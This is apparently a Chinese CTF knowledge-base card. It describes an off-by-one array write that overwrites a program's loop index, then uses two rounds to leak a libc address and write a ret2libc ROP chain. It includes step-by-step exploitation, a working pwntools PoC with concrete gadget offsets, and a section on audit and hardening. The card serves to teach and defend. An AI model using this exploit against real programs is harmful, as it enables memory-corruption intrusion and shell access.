---
id: ctf-pwn-array-tail-offbyone-overwrite-loop-index-libc-leak-rop
title: 数组尾下标 +1 越界覆盖循环下标：两轮构造越界打印泄 libc 再写返回地址 ROP
type: scenario
domain: ctf
path: ctf/pwn
technique: array-tail-offbyone-loop-index-overlap-libc-leak-rop
tags:
- ctf
- pwn
- array-oob
- off-by-one
- index-overlap
- libc-leak
- rop
- amd64
severity: high
confidence: high
status: verified
created: '2026-12-12'
updated: '2026-12-12'
verification:
  verified_by: V1082
  verified_at: '2026-12-12T17:46:13+08:00'
  notes: 已对照原文与全部21张图核对：图06确认while(index<num)中printf(++index)后scanf(%ld,&arr[index+1])的off-by-one写；图04确认arr[0]&1==0则break；图02确认srand(time(0))；图07确认arr[17]槽与flower数量及当前下标变量相邻；图08为shell读flag回显，利用链打通。卡中两轮构造(0x0000001300000013泄libc、0x0000001200000016覆盖返回地址ROP)与原文exp一致。无比赛名与URL泄漏字段；affected_versions不适用；dedup最高related 0.9143为int-array-oob直接覆盖返回地址卡，机制不同判new成立。未验证点：未在本机复跑。
url: /docs/ctf/pwn/ctf-pwn-array-tail-offbyone-overwrite-loop-index-libc-leak-rop/
draft: false
kb_aliases:
- 数组下标 +1 越界
- 覆盖数组当前下标
- 打印数组泄 libc
- 两次越界构造 ROP
- 数组尾后 8 字节控制下标
---

## 一句话结论

循环用 `scanf("%ld", &arr[index + 1])` 写在自增后的下标再加 1 的位置，输入上界 16 时最后一次写落到数组尾后 `arr[17]`；该 8 字节与相邻的「数组当前下标 / 循环上限」两个 4 字节变量重叠，第一次写入 `0x0000001300000013` 把下标改成 19，程序随后打印数组时从 19 号位置读出 libc 指针；第二次写入 `0x0000001200000016` 调整下标/上限后，后续输入把 `ret`、`pop rdi`、`/bin/sh`、`system` 依次写进返回地址槽，ret2libc 拿 shell。

## 原理

- **代码形态**：`while (index < num) { printf("... %d : ", ++index); scanf("%ld", &arr[index + 1]); }`。数组按元素 0..16 设计，但每轮先自增 `index` 再取 `index + 1` 作为写地址，`num = 16` 时最后一轮恰好写到 `arr[17]`，越过数组上界一个元素。
- **越界 8 字节的布局**：数组元素是 8 字节 `long`；`arr[17]` 与相邻的 4 字节循环变量（当前下标、上限）落在同一组栈槽，输入的高/低 32 位分别改写这两个变量。这正是「越界一个元素」能把循环下标变成任意值的根源。
- **第一次越界用于泄露**：输入 `0x0000001300000013`（高低 32 位都是 19）把下标和上限都改成 19；循环结束后程序会把数组内容打印出来（越界读），从 19 号位置打印出的就是栈上的 libc 返回地址。exp 解析该十进制值并减 libc 偏移 `0x29d90` 得到基址（偏移随目标 libc 变化）。
- **第二次越界用于写返回地址**：输入 `0x0000001200000016`（低 32 位 `0x16 = 22`、高 32 位 `0x12 = 18`）把下标/上限改成新的组合，循环继续用 `scanf` 把后续 4 个 8 字节值写到返回地址区域；依次布置 `ret`（栈对齐）、`pop rdi`、`/bin/sh`、`system`。
- **为什么成立**：循环边界只比较用户输入的 `num` 与自增后的下标，没有对 `index + 1` 做数组上界检查；越界槽恰好紧邻循环指标变量；数组打印循环又提供了一个越界读的泄露原语，二者组合形成「写指标 → 越界读泄 libc → 再写指标 → 越界写 ROP」的两轮链。
- **随机数校验的可选绕过**：`init` 用 `srand(time(0))`；若循环前有 `arr[0] & 1` 之类的 break 校验，可在同一秒本地用同版本 libc 复算 `rand() % 30` 的奇偶，决定发送 1 或 0 通过（见关联卡）。

## 触发条件

- 程序用固定大小数组加自增下标循环读入，写入位置比当前下标多 1（或存在类似 off-by-one 写）。
- 数组尾后紧邻循环下标/上限等控制变量，且这些变量决定后续写位置。
- 程序在循环后会把数组内容打印出来（越界读泄露），或存在其他泄露原语。
- 目标 libc 版本已知，能计算 `system`、`/bin/sh` 与 gadget 偏移；PIE 与否不影响本链（泄露的是 libc 地址）。

## 利用步骤

1. 用 gdb 确认数组基址、`arr[17]` 与下标/上限变量的相对布局，以及打印循环读取的越界位置和返回地址偏移。
2. 第一次连接：输入 `num = 16`，前 15 次输入 `0`，最后一次输入 `0x0000001300000013`；从打印结果中取越界位置的值，减 libc 偏移得基址。
3. 第二次连接：同样填 15 个 `0`，再输入 `0x0000001200000016`；随后依次输入 `ret`、`pop rdi`、`/bin/sh`、`system` 地址。
4. 等待函数返回执行 `system("/bin/sh")`；若存在随机数校验，按时间种子本地复算后先通过。
5. 若 libc 偏移或栈布局不同，以 gdb 中的实际越界槽和打印位置为准调整 payload。

## PoC

```python
# 仅示意；libc 偏移与 gadget 按目标环境调整
io.sendlineafter('time?\n', '16')
for _ in range(15):
    io.sendlineafter(': ', '0')
io.sendlineafter(': ', str(0x0000001300000013))
io.recvuntil('+ 1 + ')
libc_base = int(io.recvuntil(' + ')[:-3]) - 0x29d90

io.sendlineafter('time?\n', '16')
for _ in range(15):
    io.sendlineafter(': ', '0')
io.sendlineafter(': ', str(0x0000001200000016))
io.sendlineafter(': ', str(libc_base + 0x29139))          # ret 对齐
io.sendlineafter(': ', str(libc_base + 0x2a3e5))          # pop rdi
io.sendlineafter(': ', str(libc_base + next(libc.search(b'/bin/sh\x00'))))
io.sendlineafter(': ', str(libc_base + libc.symbols['system']))
io.interactive()
```

说明：原文偏移 `0x29d90`（libc 基址）、`0x29139`（ret）、`0x2a3e5`（pop rdi）为该题 libc 值；越界输入的 64 位常量按实际栈布局调整。

## 变体与关联

- 变体：数组元素改成 4 字节 `int` 时，越界一个元素只覆盖一个 4 字节控制变量，可用多轮循环逐步扩大下标，形成逐 32 位可控栈写；不同架构的布局需重新定位。
- 关联：数组下标与循环变量重叠导致任意栈字写的 32 位变体见 [[ctf-pwn-bill-array-index-loop-stack-word-write-ret2libc]]；直接用未校验下标 `arr[idx]` 覆盖返回地址见 [[ctf-pwn-int-array-oob-index-ret-overwrite]]；时间种子预测见 [[ctf-pwn-srand-time-rand-sequence-prediction]]。
- 边界：数组尾后不是控制变量、打印循环被移除、或越界槽落在 canary 上时会失败；此时需改找其他相邻变量或泄露路径。

## 检测与防御

- 代码审计：搜索 `arr[index + 1]`、`arr[++index]` 这类「先自增/再加偏移」的写数组模式，确认写入位置是否可能超过数组上界；检查循环后打印数组的越界读。
- 编译加固：开启 canary/FORTIFY/ASan；把数组与循环控制变量分开布局，避免相邻重叠；对用户输入的下标做上下界校验。
- 运行时：对异常的大下标、循环结束后的越界打印以及栈上控制变量被改写的行为做监控（真实业务代码更应避免用户可控下标）。
